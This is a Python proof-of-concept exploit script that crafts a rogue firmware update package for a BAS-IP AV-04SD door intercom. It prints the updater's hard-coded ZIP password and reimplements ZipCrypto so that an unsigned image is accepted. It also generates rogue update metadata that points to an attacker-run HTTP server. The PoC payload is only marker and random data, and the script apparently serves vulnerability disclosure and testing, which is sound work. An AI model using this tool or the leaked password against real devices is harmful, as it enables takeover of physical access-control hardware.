#!/usr/bin/env python3
"""BAS-IP AV-04SD (firmware B16-24, 3.14.2) - build a rogue OTA bundle for bas_upd.

The vendor updater /dnake/bin/bas_upd fetches "version.json" and the image it
points to over plain HTTP and unpacks a ZIP whose members are "encrypted" with
the password hard-coded in the binary ("Sheej2hu", .text offset 0x28d8). The
only integrity check is the ZIP CRC-32 ("bas_upd check"). This script re-creates
such a package from attacker-chosen content with a from-scratch implementation
of the traditional PKWARE cipher (no external zip tool needed).

usage:
  python3 -I craft_ota.py <outdir> [--password PASSWORD] [--tamper crc|password|suffix]

bas_upd ignores packages <= 0xFA000 (16,384,000) bytes in its work directory,
so the default payload is 16.6 MB.

Produces in <outdir>:
  ota.img          attacker-controlled partition image (marker + random data)
  poc-ota.img      ZipCrypto "encrypted" ZIP {version.json, av-04sd-9.99.99.img}
  version.json     rogue update metadata pointing at poc-ota.img
"""
import argparse, json, pathlib, random, struct, zipfile, zlib

CRC_TABLE = []
for i in range(256):
    c = i
    for _ in range(8):
        c = (c >> 1) ^ (0xEDB88320 if c & 1 else 0)
    CRC_TABLE.append(c)

MEMBER = "av-04sd-9.99.99.img"


class ZipCrypto:
    """Traditional PKWARE encryption as implemented by minizip / Info-ZIP."""

    def __init__(self, password):
        self.k = [0x12345678, 0x23456789, 0x34567890]
        for b in password.encode("latin-1"):
            self._update(b)

    def _crc(self, old, b):
        return (old >> 8) ^ CRC_TABLE[(old ^ b) & 0xFF]

    def _update(self, b):
        self.k[0] = self._crc(self.k[0], b)
        self.k[1] = (self.k[1] + (self.k[0] & 0xFF)) * 134775813 + 1 & 0xFFFFFFFF
        self.k[2] = self._crc(self.k[2], self.k[1] >> 24)

    def _stream(self):
        t = (self.k[2] | 2) & 0xFFFF
        return ((t * (t ^ 1)) >> 8) & 0xFF

    def encrypt(self, plain, check_byte):
        out = bytearray()
        hdr = bytes(random.getrandbits(8) for _ in range(11)) + bytes([check_byte])
        for b in hdr:
            out.append(self._stream() ^ b)
            self._update(b)
        for b in plain:
            out.append(self._stream() ^ b)
            self._update(b)
        return bytes(out)


def zip_store_encrypted(members, password, tamper=None):
    """members: [(name, data)], written with method "stored", flag bit 0 set."""
    out, central = bytearray(), bytearray()
    time, date = 0x0000, 0x2100                           # 00:00:00, 1980-01-01
    for name, data in members:
        crc = zlib.crc32(data) & 0xFFFFFFFF
        stored_crc = crc ^ 1 if tamper == "crc" else crc   # wrong CRC-32 -> "crc error"
        body = ZipCrypto(password).encrypt(data, crc >> 24)
        offset = len(out)
        out += struct.pack("<IHHHHHIIIHH", 0x04034B50, 20, 0x0001, 0, time, date,
                           stored_crc, len(body), len(data), len(name), 0) + name + body
        central += struct.pack("<IHHHHHHIIIHHHHHII", 0x02014B50, 20, 20, 0x0001, 0, time, date,
                               stored_crc, len(body), len(data), len(name), 0, 0, 0, 0, 0, offset) + name
    eocd = struct.pack("<IHHHHIIH", 0x06054B50, 0, 0, len(members), len(members),
                       len(central), len(out), 0)
    return bytes(out + central + eocd)


ap = argparse.ArgumentParser()
ap.add_argument("outdir")
ap.add_argument("--password", default="Sheej2hu")
ap.add_argument("--tamper", choices=["crc", "password", "suffix"], default=None,
                help="crc: wrong stored CRC-32; password: wrong ZipCrypto password; "
                     "suffix: package name without the '.img' extension")
ap.add_argument("--server", default="http://127.0.0.1:8080")
ap.add_argument("--version", default="9.99.99")
ap.add_argument("--size", type=int, default=16_600_000,
                help="payload size; bas_upd only considers files > 0xFA000 bytes in its work dir")
a = ap.parse_args()
out = pathlib.Path(a.outdir)
out.mkdir(parents=True, exist_ok=True)

marker = (b"BAS-IP AV-04SD / B16-24 PoC: attacker-controlled image, no vendor signature,\n"
          b"accepted by the vendor updater bas_upd (ZIP password + CRC-32 only)\n")
payload = marker + random.Random(0x1624).randbytes(a.size - len(marker))   # incompressible
(out / "ota.img").write_bytes(payload)

password = "not-the-vendor-password" if a.tamper == "password" else a.password
meta = json.dumps({
    "device_name": "AV-04SD", "device_model": "av-04sd", "device_type": "Panel",
    "version": a.version, "name": a.version, "date": "29.12.2026",
    "commit_hash": "attacker",
    "description": ["<p>Attacker-crafted package served by a rogue update server "
                    "(emulation PoC, B16-24).</p>"],
    "url_address": a.server + "/poc-ota.img",
}, indent=4) + "\n"
(out / "version.json").write_text(meta)
# same layout as the vendor package: <version.json, *.img>, both ZipCrypto members
package = zip_store_encrypted([(b"version.json", meta.encode()), (MEMBER.encode(), payload)],
                              password, a.tamper)
name = "poc-ota.img" if a.tamper != "suffix" else "poc-ota.bin"
(out / name).write_bytes(package)

# self-check with Python's zipfile: must open with the known password
z = zipfile.ZipFile(out / name)
info = z.getinfo(MEMBER)
try:
    got = z.read(MEMBER, pwd=a.password.encode())
    note = f"opens with password {a.password!r}: payload identical={got == payload}"
except (RuntimeError, zipfile.BadZipFile) as e:
    note = f"does NOT open with {a.password!r} (expected for --tamper): {e}"
print(f"{out / name}: members={z.namelist()} flag={info.flag_bits:#06x} "
      f"csize={info.compress_size} usize={info.file_size} crc32={info.CRC:#010x}; {note}")
